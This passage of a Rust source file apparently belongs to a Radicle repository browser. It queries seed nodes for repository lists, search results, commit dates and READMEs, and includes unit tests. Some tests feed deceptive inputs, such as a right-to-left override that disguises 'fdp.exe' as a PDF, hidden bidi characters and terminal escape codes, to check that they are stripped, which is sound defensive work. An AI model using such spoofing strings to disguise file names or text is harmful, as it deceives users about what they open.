    last_commit: Option<serde_json::Value>,
}

/// A time from a seed node as seconds since 1970. Milliseconds, as
/// `lastCommit` is sent, are told apart by their size.
fn seconds_from(value: Option<&serde_json::Value>) -> Option<i64> {
    let value = value?.as_f64()?;
    if !value.is_finite() || value <= 0. {
        return None;
    }
    let seconds = if value > 1e11 { value / 1000. } else { value };
    Some(seconds as i64)
}

/// A repository as `/repos/search` returns it: flatter, and without counts.
#[derive(Deserialize)]
struct SeedSearchRepo {
    rid: String,
    #[serde(default)]
    seeds: u32,
    #[serde(default)]
    delegates: Vec<SeedDelegate>,
    #[serde(default)]
    payloads: SeedSearchPayloads,
}

#[derive(Deserialize, Default)]
struct SeedSearchPayloads {
    #[serde(rename = "xyz.radicle.project")]
    project: Option<SeedProjectData>,
}

fn non_blank(text: Option<String>) -> Option<String> {
    text.filter(|text| !text.trim().is_empty())
}

impl From<SeedRepo> for SearchResult {
    fn from(repo: SeedRepo) -> Self {
        let (data, meta) = match repo.payloads.project {
            Some(project) => (Some(project.data), project.meta),
            None => (None, SeedProjectMeta::default()),
        };
        let (name, description) = match data {
            Some(data) => (data.name, data.description),
            None => (None, None),
        };
        SearchResult::Repo(RepoResult {
            rid: repo.rid,
            name,
            description: non_blank(description),
            delegates: Some(repo.delegates.into_iter().map(|d| d.id).collect()),
            head: meta.head,
            seeding: Some(repo.seeding),
            // The seed reports open and closed counts; the open ones are shown.
            patches: Some(meta.patches.map_or(0, |count| count.open)),
            issues: Some(meta.issues.map_or(0, |count| count.open)),
            timestamp: None,
        })
    }
}

impl From<SeedSearchRepo> for SearchResult {
    fn from(repo: SeedSearchRepo) -> Self {
        let (name, description) = match repo.payloads.project {
            Some(data) => (data.name, data.description),
            None => (None, None),
        };
        SearchResult::Repo(RepoResult {
            rid: repo.rid,
            name,
            description: non_blank(description),
            delegates: Some(repo.delegates.into_iter().map(|d| d.id).collect()),
            // Not in the search answer. `repo_detail` fills them in.
            head: None,
            seeding: Some(repo.seeds),
            patches: None,
            issues: None,
            timestamp: None,
        })
    }
}

fn parse_seed_list(json: &str) -> Result<Vec<SearchResult>> {
    let repos: Vec<SeedRepo> =
        serde_json::from_str(json).context("Could not read the seed node's repository list")?;
    Ok(valid(repos.into_iter().map(SearchResult::from).collect()))
}

fn parse_seed_search(json: &str) -> Result<Vec<SearchResult>> {
    let repos: Vec<SeedSearchRepo> =
        serde_json::from_str(json).context("Could not read the seed node's search answer")?;
    Ok(valid(repos.into_iter().map(SearchResult::from).collect()))
}

/// Splits a search into its plain words and its `type:` filters.
fn split_query(query: &str) -> (Vec<String>, Vec<String>) {
    let mut words = Vec::new();
    let mut kinds = Vec::new();
    for token in query.split_whitespace() {
        match token.strip_prefix("type:") {
            Some(kind) => kinds.push(kind.to_lowercase()),
            None => words.push(token.to_string()),
        }
    }
    (words, kinds)
}

/// The seed node only knows repositories, so it can't answer a search that
/// asks for issues or patches alone.
pub fn fallback_can_answer(query: &str) -> bool {
    let (_, kinds) = split_query(query);
    kinds.is_empty() || kinds.iter().any(|kind| kind == "repo")
}

/// What a seed node answered in place of the search service.
pub struct FallbackAnswer {
    pub results: Vec<SearchResult>,
    /// True when the node has more matches than this one page.
    pub more: bool,
    /// Host name of the node that answered.
    pub node: String,
}

/// Asks the seed nodes, in turn, for repositories matching the query's words.
/// With no words (the Latest view) it returns the first page of a node's list.
/// Blocking: call it off the UI thread.
pub fn seed_search(query: &str, cancel: &Cancel) -> Result<FallbackAnswer> {
    with_seeds(|nodes, fetch| seed_search_on(nodes, fetch, query, cancel))
}

/// `seed_search` over the nodes given, for tests.
#[cfg(test)]
pub(crate) fn seed_search_at(
    nodes: &[String],
    query: &str,
    cancel: &Cancel,
) -> Result<FallbackAnswer> {
    seed_search_on(nodes, &fetch_seed, query, cancel).map(|(answer, _)| answer)
}

/// The first page of a node's repository list.
fn list_page(fetch: Fetcher, node: &str) -> Attempt<Vec<SearchResult>> {
    let path = format!("repos?show=all&perPage={SEED_PAGE_SIZE}&page=0");
    match fetch(node, &path) {
        Fetch::Body(json) => match parse_seed_list(&json) {
            Ok(results) => Attempt::Done(results),
            Err(error) => Attempt::Next(error.context(format!("From {}", host_of(node)))),
        },
        Fetch::NotFound => Attempt::Next(anyhow::anyhow!(
            "The seed node {} does not list repositories",
            host_of(node)
        )),
        Fetch::Unavailable(error) => Attempt::Next(error),
        Fetch::Refused(error) => Attempt::Stop(error),
    }
}

/// Whether a listed repository matches every word, by name or description.
fn matches_words(result: &SearchResult, words: &[String]) -> bool {
    let SearchResult::Repo(repo) = result else {
        return false;
    };
    let text = format!(
        "{} {}",
        repo.name.as_deref().unwrap_or(""),
        repo.description.as_deref().unwrap_or("")
    )
    .to_lowercase();
    words.iter().all(|word| text.contains(&word.to_lowercase()))
}

fn seed_search_on(
    nodes: &[String],
    fetch: Fetcher,
    query: &str,
    cancel: &Cancel,
) -> Result<(FallbackAnswer, String)> {
    let (words, _) = split_query(query);
    let (results, node) = first_answer(nodes, cancel, |node| {
        if words.is_empty() {
            return list_page(fetch, node);
        }
        let path = format!(
            "repos/search?q={}&perPage={SEED_PAGE_SIZE}&page=0",
            urlencoding::encode(&words.join(" "))
        );
        match fetch(node, &path) {
            Fetch::Body(json) => match parse_seed_search(&json) {
                Ok(results) => Attempt::Done(results),
                Err(error) => Attempt::Next(error.context(format!("From {}", host_of(node)))),
            },
            // An older node without search: filter the first page of its list.
            Fetch::NotFound => match list_page(fetch, node) {
                Attempt::Done(results) => Attempt::Done(
                    results
                        .into_iter()
                        .filter(|result| matches_words(result, &words))
                        .collect(),
                ),
                other => other,
            },
            Fetch::Unavailable(error) => Attempt::Next(error),
            Fetch::Refused(error) => Attempt::Stop(error),
        }
    })?;
    let answer = FallbackAnswer {
        more: results.len() >= SEED_PAGE_SIZE,
        results,
        node: host_of(&node),
    };
    Ok((answer, node))
}

// --- Most seeded and Featured ---

/// The repositories one seed node listed for the Most seeded or the Featured
/// view.
pub struct SeedList {
    pub results: Vec<SearchResult>,
    /// Host name of the node that answered.
    pub node: String,
    /// False when the node did not answer highest seed count first: Radar
    /// sorted its first page itself, so it is not the network's top.
    pub ordered: bool,
}

/// Only code projects are listed: an entry without the project payload has
/// no name, and is something else stored on the node.
fn named_only(results: Vec<SearchResult>) -> Vec<SearchResult> {
    results
        .into_iter()
        .filter(|result| {
            matches!(result, SearchResult::Repo(repo)
                if repo.name.as_deref().is_some_and(|name| !name.trim().is_empty()))
        })
        .collect()
}

fn seed_count(result: &SearchResult) -> u32 {
    match result {
        SearchResult::Repo(repo) => repo.seeding.unwrap_or(0),
        _ => 0,
    }
}

/// Checks that `results` come highest seed count first; if not, sorts them
/// that way (ties keep their order) and says so.
fn by_seeds(mut results: Vec<SearchResult>) -> (Vec<SearchResult>, bool) {
    let ordered = results
        .windows(2)
        .all(|pair| seed_count(&pair[0]) >= seed_count(&pair[1]));
    if !ordered {
        results.sort_by_key(|result| std::cmp::Reverse(seed_count(result)));
    }
    (results, ordered)
}

/// The repositories a seed node holds, most seeded first: one request for
/// its first page of 100 (`/repos/search` with no words). Blocking.
pub fn most_seeded(cancel: &Cancel) -> Result<SeedList> {
    with_seeds(|nodes, fetch| most_seeded_on(nodes, fetch, cancel))
}

fn most_seeded_on(nodes: &[String], fetch: Fetcher, cancel: &Cancel) -> Result<(SeedList, String)> {
    let path = format!("repos/search?q=&perPage={SEED_PAGE_SIZE}&page=0");
    let (results, node) = first_answer(nodes, cancel, |node| match fetch(node, &path) {
        Fetch::Body(json) => match parse_seed_search(&json) {
            Ok(results) => Attempt::Done(results),
            Err(error) => Attempt::Next(error.context(format!("From {}", host_of(node)))),
        },
        Fetch::NotFound => Attempt::Next(anyhow::anyhow!(
            "The seed node {} cannot rank repositories",
            host_of(node)
        )),
        Fetch::Unavailable(error) => Attempt::Next(error),
        Fetch::Refused(error) => Attempt::Stop(error),
    })?;
    // The order is checked on everything the node sent, then what is not a
    // code project is left out.
    let (results, ordered) = by_seeds(results);
    let list = SeedList {
        results: named_only(results),
        node: host_of(&node),
        ordered,
    };
    Ok((list, node))
}

/// The repositories the seed node's operator pinned, in the operator's
/// order: one request (`/repos?show=pinned`). Blocking.
pub fn featured(cancel: &Cancel) -> Result<SeedList> {
    with_seeds(|nodes, fetch| featured_on(nodes, fetch, cancel))
}

fn featured_on(nodes: &[String], fetch: Fetcher, cancel: &Cancel) -> Result<(SeedList, String)> {
    let (results, node) = first_answer(nodes, cancel, |node| {
        match fetch(node, "repos?show=pinned") {
            Fetch::Body(json) => match parse_seed_list(&json) {
                Ok(results) => Attempt::Done(results),
                Err(error) => Attempt::Next(error.context(format!("From {}", host_of(node)))),
            },
            Fetch::NotFound => Attempt::Next(anyhow::anyhow!(
                "The seed node {} does not list pinned repositories",
                host_of(node)
            )),
            Fetch::Unavailable(error) => Attempt::Next(error),
            Fetch::Refused(error) => Attempt::Stop(error),
        }
    })?;
    let list = SeedList {
        results: named_only(results),
        node: host_of(&node),
        ordered: true,
    };
    Ok((list, node))
}

/// The time of a repository's last commit, in seconds since 1970, from the
/// first page of its history (`/repos/:rid/commits?perPage=1`). `None` when
/// the answer holds no commit. Blocking.
pub fn last_commit(rid: &str, cancel: &Cancel) -> Result<Option<i64>> {
    anyhow::ensure!(is_rid(rid), "Not a repository id: {rid}");
    with_seeds(|nodes, fetch| last_commit_on(nodes, fetch, rid, cancel))
}

fn last_commit_on(
    nodes: &[String],
    fetch: Fetcher,
    rid: &str,
    cancel: &Cancel,
) -> Result<(Option<i64>, String)> {
    let path = format!("repos/{rid}/commits?perPage=1");
    first_answer(nodes, cancel, |node| match fetch(node, &path) {
        Fetch::Body(json) => match parse_last_commit(&json) {
            Ok(time) => Attempt::Done(time),
            Err(error) => Attempt::Next(error.context(format!("From {}", host_of(node)))),
        },
        Fetch::NotFound => Attempt::Next(anyhow::anyhow!(
            "The seed node {} does not have this repository",
            host_of(node)
        )),
        Fetch::Unavailable(error) => Attempt::Next(error),
        Fetch::Refused(error) => Attempt::Stop(error),
    })
}

/// Reads the commit time out of a history answer. radicle-httpd sends
/// `{"commits": [...]}`, each commit either bare or under `commit`, with the
/// time in `committer.time`; a bare list is read too.
fn parse_last_commit(json: &str) -> Result<Option<i64>> {
    let value: serde_json::Value =
        serde_json::from_str(json).context("Could not read the seed node's commit history")?;
    let commits = match &value {
        serde_json::Value::Array(commits) => Some(commits),
        other => other.get("commits").and_then(serde_json::Value::as_array),
    }
    .context("The seed node's commit history has no list of commits")?;
    Ok(commits.first().and_then(|first| {
        let commit = first.get("commit").unwrap_or(first);
        commit
            .pointer("/committer/time")
            .or_else(|| commit.pointer("/author/time"))
            .and_then(serde_json::Value::as_i64)
    }))
}

/// A delegate with the name its node announces, when it has one.
#[derive(Clone, Debug, PartialEq)]
pub struct Delegate {
    pub did: String,
    pub alias: Option<String>,
}

#[derive(Clone, Debug, PartialEq)]
pub struct Readme {
    pub name: String,
    pub content: String,
}

/// What the reading pane shows beyond the search result.
#[derive(Clone, Debug, Default, PartialEq)]
pub struct RepoDetail {
    /// The repository's name, so an issue or patch can say where it is from.
    pub name: Option<String>,
    pub head: Option<String>,
    pub seeding: u32,
    pub open_issues: u32,
    pub open_patches: u32,
    pub delegates: Vec<Delegate>,
    /// `None` with no `readme_error` means the repository has no README.
    pub readme: Option<Readme>,
    /// Why the README could not be loaded, when the request failed. Only a
    /// 404 from the seed node means there is no README.
    pub readme_error: Option<String>,
    /// The repository's description as the node has it now, for a saved
    /// entry to catch up with, with `name`. `None` when the node gave none.
    pub description: Option<String>,
    /// When the head commit was made, in seconds, when the node says.
    pub updated: Option<i64>,
    /// Host name of the node that answered.
    pub node: Option<String>,
}

#[derive(Deserialize)]
struct SeedReadme {
    #[serde(default)]
    binary: bool,
    name: Option<String>,
    content: Option<String>,
}

fn parse_repo_detail(json: &str) -> Result<RepoDetail> {
    let repo: SeedRepo =
        serde_json::from_str(json).context("Could not read the seed node's repository")?;
    let (data, meta) = match repo.payloads.project {
        Some(project) => (Some(project.data), project.meta),
        None => (None, SeedProjectMeta::default()),
    };
    let (name, description) = match data {
        Some(data) => (data.name, data.description),
        None => (None, None),
    };
    Ok(RepoDetail {
        name: non_blank(name.map(|name| shown_line(&name))),
        description: non_blank(description.map(|text| shown_text(&text))),
        updated: seconds_from(meta.last_commit.as_ref()),
        node: None,
        // An unsafe head is dropped, so no README request is built from it.
        head: meta.head.filter(|head| is_hex(head)),
        seeding: repo.seeding,
        open_issues: meta.issues.map_or(0, |count| count.open),
        open_patches: meta.patches.map_or(0, |count| count.open),
        delegates: repo
            .delegates
            .into_iter()
            .map(|delegate| Delegate {
                did: delegate.id,
                alias: non_blank(delegate.alias.map(|alias| shown_line(&alias))),
            })
            .collect(),
        readme: None,
        readme_error: None,
    })
}

/// A README the pane can show, or `None` when it is binary or empty.
fn parse_readme(json: &str) -> Result<Option<Readme>> {
    let readme: SeedReadme =
        serde_json::from_str(json).context("Could not read the seed node's README")?;
    if readme.binary {
        return Ok(None);
    }
    Ok(non_blank(readme.content).map(|content| Readme {
        name: readme
            .name
            .map(|name| shown_line(&name))
            .unwrap_or_else(|| "README".to_string()),
        content,
    }))
}

/// Turns the README request's outcome into the README and, when the
/// request failed, why. A 404 (`Ok(None)`) means there is none.
fn readme_outcome(response: Result<Option<String>>) -> (Option<Readme>, Option<String>) {
    match response.and_then(|json| json.as_deref().map(parse_readme).transpose()) {
        Ok(readme) => (readme.flatten(), None),
        Err(error) => (None, Some(format!("{error:#}"))),
    }
}

/// Loads a repository's counts, delegate names and README from the first seed
/// node that has it. Two requests to that node. A repository without a README
/// is not an error. Blocking: call it off the UI thread.
pub fn repo_detail(rid: &str, cancel: &Cancel) -> Result<RepoDetail> {
    anyhow::ensure!(is_rid(rid), "Not a repository id: {rid}");
    with_seeds(|nodes, fetch| repo_detail_on(nodes, fetch, rid, cancel))
}

fn repo_detail_on(
    nodes: &[String],
    fetch: Fetcher,
    rid: &str,
    cancel: &Cancel,
) -> Result<(RepoDetail, String)> {
    first_answer(nodes, cancel, |node| {
        let mut detail = match fetch(node, &format!("repos/{rid}")) {
            Fetch::Body(json) => match parse_repo_detail(&json) {
                Ok(detail) => detail,
                Err(error) => {
                    return Attempt::Next(error.context(format!("From {}", host_of(node))));
                }
            },
            Fetch::NotFound => {
                return Attempt::Next(anyhow::anyhow!(
                    "The seed node {} does not have this repository",
                    host_of(node)
                ));
            }
            Fetch::Unavailable(error) => return Attempt::Next(error),
            Fetch::Refused(error) => return Attempt::Stop(error),
        };
        // The README comes from the same node, so it matches the head.
        if let Err(error) = cancel.check() {
            return Attempt::Stop(error);
        }
        if let Some(head) = &detail.head {
            let response = match fetch(node, &format!("repos/{rid}/readme/{head}")) {
                Fetch::Body(json) => Ok(Some(json)),
                Fetch::NotFound => Ok(None),
                Fetch::Unavailable(error) | Fetch::Refused(error) => Err(error),
            };
            (detail.readme, detail.readme_error) = readme_outcome(response);
        }
        detail.node = Some(host_of(node));
        Attempt::Done(detail)
    })
}

// --- Display helpers ---

pub fn format_timestamp(ts: i64) -> String {
    use std::time::{SystemTime, UNIX_EPOCH};
    let now = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map_or(0, |since| {
            i64::try_from(since.as_secs()).unwrap_or(i64::MAX)
        });
    // Integer arithmetic: an oversized or millisecond value from the network
    // must not overflow. A time in the future reads as today.
    let days = now.saturating_sub(ts).max(0) / 86400;
    if days == 0 {
        t!("time.today")
    } else if days == 1 {
        t!("time.yesterday")
    } else if days < 7 {
        tn!("time.days", days)
    } else if days < 30 {
        tn!("time.weeks", days / 7)
    } else if days < 365 {
        tn!("time.months", days / 30)
    } else {
        tn!("time.years", days / 365)
    }
}

/// Host name of the first seed node configured, for web links to a result
/// no node has answered for yet.
pub fn first_seed_host() -> String {
    host_of(seed_urls().first().map_or("", String::as_str))
}

/// Which node a web link goes through: the one that answered for this
/// repository, else the one that gave the results on screen, else the first
/// configured one.
pub fn link_node(
    detail_node: Option<&str>,
    results_node: Option<&str>,
    first: impl FnOnce() -> String,
) -> String {
    detail_node
        .or(results_node)
        .filter(|node| !node.is_empty())
        .map_or_else(first, str::to_string)
}

/// Radicle's web explorer. app.radicle.xyz redirects here.
pub const WEB_EXPLORER: &str = "https://radicle.network";

/// How the explorer addresses a file of a repository: the repository's
/// address, this, then the file's path. Checked on the live site on
/// 2026-12-12.
const APP_FILE_PATH: &str = "/tree/";

/// The web address under which a repository's files are, through `node`,
/// ending in `/`: `docs/guide.md` there is that file.
pub fn app_files_url(node: &str, rid: &str) -> String {
    format!("{}{APP_FILE_PATH}", app_url(node, rid, Kind::Repo, None))
}

pub fn app_url(node: &str, rid: &str, kind: Kind, id: Option<&str>) -> String {
    let base = format!("{WEB_EXPLORER}/nodes/{node}/{rid}");
    match (kind, id) {
        (Kind::Issue, Some(id)) => format!("{base}/issues/{id}"),
        (Kind::Patch, Some(id)) => format!("{base}/patches/{id}"),
        _ => base,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    const SAMPLE: &str = r#"{"results":[
        {"type":"repo","rid":"rad:z3gqcJUoA1n9HaHKufZs5FCSGazv5","name":"heartwood",
         "description":"Radicle Heartwood Protocol & Stack","seeding":120,"patches":4,"issues":9,"timestamp":1700000000},
        {"type":"issue","rid":"rad:z3gqcJUoA1n9HaHKufZs5FCSGazv5","id":"abc123","title":"Sync stalls","timestamp":1700000100},
        {"type":"patch","rid":"rad:z3gqcJUoA1n9HaHKufZs5FCSGazv5","id":"def456","title":"Fix fetch"}
    ]}"#;

    fn sample() -> Vec<SearchResult> {
        serde_json::from_str::<ApiResponse>(SAMPLE).unwrap().results
    }

    #[test]
    fn parses_all_three_result_types() {
        let kinds: Vec<Kind> = sample().iter().map(SearchResult::kind).collect();
        assert_eq!(kinds, vec![Kind::Repo, Kind::Issue, Kind::Patch]);
    }

    #[test]
    fn builds_app_urls_per_kind() {
        let results = sample();
        assert_eq!(
            results[0].url_on("rosa.radicle.network"),
            "https://radicle.network/nodes/rosa.radicle.network/rad:z3gqcJUoA1n9HaHKufZs5FCSGazv5"
        );
        assert!(
            results[1]
                .url_on("seed.example")
                .ends_with("/nodes/seed.example/rad:z3gqcJUoA1n9HaHKufZs5FCSGazv5/issues/abc123")
        );
        assert!(results[2].url_on("x").ends_with("/patches/def456"));
        assert_eq!(
            app_files_url("seed.example", "rad:z1"),
            "https://radicle.network/nodes/seed.example/rad:z1/tree/"
        );
    }

    #[test]
    fn a_link_goes_through_the_node_that_answered() {
        let first = || "iris.radicle.xyz".to_string();
        assert_eq!(
            link_node(Some("rosa.radicle.xyz"), Some("seed.example"), first),
            "rosa.radicle.xyz"
        );
        assert_eq!(link_node(None, Some("seed.example"), first), "seed.example");
        assert_eq!(link_node(None, None, first), "iris.radicle.xyz");
        assert_eq!(link_node(Some(""), None, first), "iris.radicle.xyz");
    }

    #[test]
    fn radar_asks_the_nodes_and_opens_the_site_radicle_network_uses() {
        // radicle.network's own search asks oak, which knows the most seeds.
        assert_eq!(DEFAULT_SEEDS[0], "https://oak.radicle.garden");
        // The others under their current names, not the old radicle.xyz ones.
        assert!(
            DEFAULT_SEEDS
                .iter()
                .all(|seed| !seed.contains("radicle.xyz")),
            "{DEFAULT_SEEDS:?}"
        );
        assert_eq!(
            app_url("oak.radicle.garden", "rad:z1", Kind::Patch, Some("ab")),
            "https://radicle.network/nodes/oak.radicle.garden/rad:z1/patches/ab"
        );
        assert_eq!(
            app_files_url("oak.radicle.garden", "rad:z1"),
            "https://radicle.network/nodes/oak.radicle.garden/rad:z1/tree/"
        );
    }

    #[test]
    fn the_detail_carries_the_name_description_and_date_the_node_has() {
        let detail = parse_repo_detail(
            r#"{"payloads":{"xyz.radicle.project":{"data":{"name":"heartwood","description":"Protocol"},
                "meta":{"head":"d7d3","lastCommit":1700000000000}}},"delegates":[],"rid":"rad:zwTx","seeding":5}"#,
        )
        .unwrap();
        assert_eq!(detail.name.as_deref(), Some("heartwood"));
        assert_eq!(detail.description.as_deref(), Some("Protocol"));
        assert_eq!(detail.updated, Some(1_700_000_000));
        // Seconds are taken as they are; no date, or a blank text, is none.
        let detail = parse_repo_detail(
            r#"{"payloads":{"xyz.radicle.project":{"data":{"name":"x","description":" "},
                "meta":{"lastCommit":1700000000}}},"delegates":[],"rid":"rad:zwTx"}"#,
        )
        .unwrap();
        assert_eq!(detail.updated, Some(1_700_000_000));
        assert_eq!(detail.description, None);
        let detail = parse_repo_detail(
            r#"{"payloads":{"xyz.radicle.project":{"data":{"name":"x"},"meta":{"head":"d7d3"}}},"delegates":[],"rid":"rad:zwTx"}"#,
        )
        .unwrap();
        assert_eq!(detail.updated, None);
    }

    #[test]
    fn index_keys_keep_repo_issue_and_patch_apart() {
        let mut index = LocalIndex::default();
        for result in sample() {
            assert!(index.set(&result, true));
        }
        assert_eq!(index.entries.len(), 3);
        let repo = &sample()[0];
        // Saving what is saved, or removing what isn't, changes nothing.
        assert!(!index.set(repo, true));
        assert!(index.set(repo, false));
        assert!(!index.set(repo, false));
        assert!(!index.contains(repo));
        assert_eq!(index.entries.len(), 2);
    }

    #[test]
    fn text_match_is_case_insensitive_and_covers_description() {
        let results = sample();
        assert!(results[0].matches_text("HEART"));
        assert!(results[0].matches_text("protocol"));
        assert!(results[1].matches_text("  "));
        assert!(!results[2].matches_text("heartwood-nope"));
    }

    #[test]
    fn hidden_characters_are_taken_out_of_what_is_shown() {
        // A right-to-left override would show "evil\u{202E}fdp.exe" as
        // "evilexe.pdf".
        assert_eq!(shown_line("evil\u{202E}fdp.exe"), "evilfdp.exe");
        assert_eq!(
            shown_line("a\u{202A}b\u{202B}c\u{202C}d\u{202D}e\u{2066}f\u{2067}g\u{2068}h\u{2069}i"),
            "abcdefghi"
        );
        assert_eq!(shown_line("\u{200E}x\u{200F}y\u{061C}z"), "xyz");
        assert_eq!(
            shown_line("bell\u{7}\u{1B}[31m\u{0}\u{85}\u{9B}"),
            "bell[31m"
        );
        // One line: breaks become spaces.
        assert_eq!(shown_line("two\nlines\tand\r\n"), "two lines and ");
        // Several lines: breaks and tabs stay, carriage returns go.
        assert_eq!(shown_text("one\r\ntwo\tthree\u{202E}"), "one\ntwo\tthree");
        // Ordinary text in any script is untouched.
        assert_eq!(shown_text("héllo 世界 مرحبا 👩‍💻"), "héllo 世界 مرحبا 👩‍💻");
    }

    #[test]
    fn results_lose_hidden_characters_but_keep_their_ids() {
        let json = r#"{"results":[
            {"type":"repo","rid":"rad:z3gqcJUoA1n9HaHKufZs5FCSGazv5","name":"heart\u202Ewood",
             "description":"line one\u0007\nline two\u2066"},
            {"type":"issue","rid":"rad:z3gqcJUoA1n9HaHKufZs5FCSGazv5","id":"abc123",
             "title":"Fix\u200F it\nnow","description":"x\u202Dy"}
        ]}"#;
        let results = parse_results(json).unwrap();
        assert_eq!(results[0].title(), "heartwood");
        assert_eq!(results[0].description(), "line one\nline two");
        assert_eq!(results[0].rid(), "rad:z3gqcJUoA1n9HaHKufZs5FCSGazv5");
        assert_eq!(results[1].title(), "Fix it now");
        assert_eq!(results[1].description(), "xy");
        assert_eq!(results[1].id(), Some("abc123"));

        let seed = parse_seed_search(
            r#"[{"rid":"rad:z3Jc","payloads":{"xyz.radicle.project":
                {"name":"\u202Eabc","description":"d\u0000"}}}]"#,
        )
        .unwrap();
        assert_eq!(seed[0].title(), "abc");
        assert_eq!(seed[0].description(), "d");

        // Entries read from the saved index are cleaned for showing, and the
        // file keeps them as they were.
        let index: LocalIndex = serde_json::from_str(
            r#"{"entries":{"rad:zx":{"type":"repo","rid":"rad:zx","name":"a\u202Eb"}}}"#,
        )
        .unwrap();
        assert_eq!(index.entries["rad:zx"].title(), "ab");
        assert!(
            serde_json::to_string(&index)
                .unwrap()
                .contains("a\u{202E}b")
        );
    }

    #[test]
    fn delegate_names_and_the_readme_name_lose_hidden_characters() {
        let detail = parse_repo_detail(
            r#"{"rid":"rad:zwTx","delegates":[{"id":"did:key:z6Mkg","alias":"li\u202Ew\n"}]}"#,
        )
        .unwrap();
        assert_eq!(detail.delegates[0].alias.as_deref(), Some("liw "));
        assert_eq!(detail.delegates[0].did, "did:key:z6Mkg");
        let named = parse_repo_detail(
            r#"{"rid":"rad:zwTx","payloads":{"xyz.radicle.project":{"data":{"name":"heart\u202Ewood"}}}}"#,
        )
        .unwrap();
        assert_eq!(named.name.as_deref(), Some("heartwood"));
        let readme =
            parse_readme(r##"{"binary":false,"name":"READ\u202EME.md","content":"# Hi"}"##)
                .unwrap()
                .unwrap();
        assert_eq!(readme.name, "README.md");
    }

    const SEED_SAMPLE: &str = r#"[
        {"payloads":{"xyz.radicle.project":{"data":{"defaultBranch":"main","description":"Radicle CI broker","name":"radicle-ci-broker"},
          "meta":{"head":"d7d3","issues":{"open":77,"closed":115},"patches":{"open":2,"draft":0,"archived":10,"merged":326}}}},
         "delegates":[{"id":"did:key:z6Mkg","alias":"liw"},{"id":"did:key:z6Mks"}],
         "threshold":1,"visibility":{"type":"public"},"rid":"rad:zwTx","seeding":40},
        {"payloads":{},"delegates":[],"rid":"rad:zBare","seeding":3},
        {"payloads":{"xyz.radicle.project":{"data":{"description":"","name":"infra"}}},"rid":"rad:zNfra"}
    ]"#;

    #[test]
    fn seed_list_repos_become_repo_results() {
        let repos = parse_seed_list(SEED_SAMPLE).unwrap();
        assert_eq!(repos.len(), 3);
        let SearchResult::Repo(first) = &repos[0] else {
            panic!("expected a repo")
        };
        assert_eq!(first.name.as_deref(), Some("radicle-ci-broker"));
        assert_eq!(first.seeding, Some(40));
        assert_eq!(first.issues, Some(77));
        assert_eq!(first.patches, Some(2));
        assert_eq!(first.head.as_deref(), Some("d7d3"));
        assert_eq!(first.delegates.as_ref().map(Vec::len), Some(2));
        assert_eq!(repos[1].title(), "(unnamed)");
        assert_eq!(repos[2].description(), "");
    }

    #[test]
    fn seed_search_repos_have_seeds_but_no_counts() {
        let repos = parse_seed_search(
            r#"[{"rid":"rad:z3Jc","payloads":{"xyz.radicle.crefs":{"rules":{}},
                "xyz.radicle.project":{"defaultBranch":"main","description":"An archive","name":"GTAVI-Recomp"}},
                "delegates":[{"id":"did:key:z6Mkh","alias":"cnocnalog"}],"seeds":2}]"#,
        )
        .unwrap();
        let SearchResult::Repo(repo) = &repos[0] else {
            panic!("expected a repo")
        };
        assert_eq!(repo.name.as_deref(), Some("GTAVI-Recomp"));
        assert_eq!(repo.seeding, Some(2));
        assert_eq!(
            (repo.issues, repo.patches, repo.head.clone()),
            (None, None, None)
        );
    }

    #[test]
    fn repo_detail_reads_counts_and_delegate_names() {
        let one = &SEED_SAMPLE
            [SEED_SAMPLE.find('{').unwrap()..SEED_SAMPLE.find("\"seeding\":40}").unwrap() + 13];
        let detail = parse_repo_detail(one).unwrap();
        assert_eq!(
            (detail.seeding, detail.open_issues, detail.open_patches),
            (40, 77, 2)
        );
        assert_eq!(detail.head.as_deref(), Some("d7d3"));
        assert_eq!(detail.name.as_deref(), Some("radicle-ci-broker"));
        assert_eq!(detail.delegates[0].alias.as_deref(), Some("liw"));
        assert_eq!(detail.delegates[1].alias, None);
    }

    #[test]
    fn readme_is_skipped_when_binary_or_empty() {
        let readme = parse_readme(r##"{"binary":false,"name":"README.md","content":"# Hi"}"##)
            .unwrap()
            .unwrap();
        assert_eq!(
            (readme.name.as_str(), readme.content.as_str()),
            ("README.md", "# Hi")
        );
        assert!(
            parse_readme(r#"{"binary":true,"name":"README","content":"x"}"#)
                .unwrap()
                .is_none()
        );
        assert!(
            parse_readme(r#"{"binary":false,"name":"README","content":" "}"#)
                .unwrap()
                .is_none()
        );
    }

    #[test]
    fn only_a_404_means_there_is_no_readme() {
        let (readme, error) = readme_outcome(Ok(None));
        assert!(readme.is_none() && error.is_none());
        let (readme, error) = readme_outcome(Ok(Some(
            r#"{"binary":false,"name":"README","content":"hi"}"#.to_string(),
        )));
        assert!(readme.is_some() && error.is_none());
        let (readme, error) = readme_outcome(Err(anyhow::anyhow!(
            "The seed node iris.radicle.xyz returned status 503"
        )));
        assert!(readme.is_none());
        assert!(error.unwrap().contains("503"));
        let (readme, error) = readme_outcome(Ok(Some("<html>".to_string())));
        assert!(readme.is_none() && error.is_some());
    }

    #[test]
    fn fallback_only_answers_searches_that_include_repos() {
        assert!(fallback_can_answer("heartwood"));
        assert!(fallback_can_answer("type:repo"));
        assert!(!fallback_can_answer("type:issue"));
        assert!(!fallback_can_answer("type:patch sync"));
    }

    /// A node, a path prefix and what that node answers for it.
    type FakeAnswer = (&'static str, &'static str, fn() -> Fetch);

    /// A fake network: answers by node and path, and records every request.
    struct FakeSeeds {
        answers: Vec<FakeAnswer>,
        asked: std::sync::Mutex<Vec<String>>,
    }

    impl FakeSeeds {
        fn new(answers: Vec<FakeAnswer>) -> Self {
            FakeSeeds {
                answers,
                asked: std::sync::Mutex::new(Vec::new()),
            }
        }

        fn fetch(&self, node: &str, path: &str) -> Fetch {
            self.asked.lock().unwrap().push(format!("{node} {path}"));
            self.answers
                .iter()
                .find(|(n, prefix, _)| node == *n && path.starts_with(prefix))
                .map_or(Fetch::NotFound, |(_, _, answer)| answer())
        }

        fn asked(&self) -> Vec<String> {
            self.asked.lock().unwrap().clone()
        }
    }

    fn nodes() -> Vec<String> {
        vec![
            "https://a.example".to_string(),
            "https://b.example".to_string(),
        ]
    }

    fn down() -> Fetch {
        Fetch::Unavailable(anyhow::anyhow!("Could not reach the seed node"))
    }

    fn search_body() -> Fetch {
        Fetch::Body(
            r#"[{"rid":"rad:z3Jc","payloads":{"xyz.radicle.project":{"name":"heartwood","description":"Protocol"}},"delegates":[],"seeds":9}]"#
                .to_string(),
        )
    }

    fn list_body() -> Fetch {
        Fetch::Body(SEED_SAMPLE.to_string())
